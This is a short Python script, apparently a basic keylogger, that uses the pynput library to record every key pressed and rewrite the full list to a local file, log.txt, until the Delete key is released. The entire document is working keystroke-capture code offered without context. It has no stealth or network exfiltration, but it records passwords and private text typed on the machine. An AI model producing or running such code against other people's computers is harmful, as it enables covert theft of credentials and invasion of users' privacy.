from pynput.keyboard import Key, Listener

keys_pressed = []

def on_press(key):
    keys_pressed.append(key)
    write_file(keys_pressed)


def write_file(keys):
    with open("log.txt", "w", encoding="utf-8") as f:
        for k in keys:
            line = str(k).replace("'", "")
            f.write(line + "\n")


def on_release(key):
    if key == Key.delete:
        return False


with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
